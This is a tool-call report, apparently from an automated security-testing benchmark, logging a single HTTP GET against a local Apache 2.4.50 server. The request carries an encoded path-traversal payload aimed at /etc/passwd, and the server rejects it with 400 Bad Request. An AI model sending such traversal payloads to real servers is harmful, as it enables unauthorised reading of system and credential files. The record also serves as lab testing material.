# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: manual_path_traversal_baseline
- **Call ID**: 3ETZCpKX4sQv96jRhs5ibhcXT4W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32835/manual/.%2e/%2e%2e/etc/passwd
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32835/manual/.%2e/%2e%2e/etc/passwd)
[info] request packet (199 bytes):
GET /manual/.%2e/%2e%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32835 is open
[info] dns: 168ns, connect: 270.496µs, server: 1.257983ms, total: 1.968863ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:199] saved to /home/djx/yakit-projects/temp/http-request-1710514583.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-2442986991.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Sun, 31 May 2026 05:13:15 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

``````````

## STDERR

(empty)
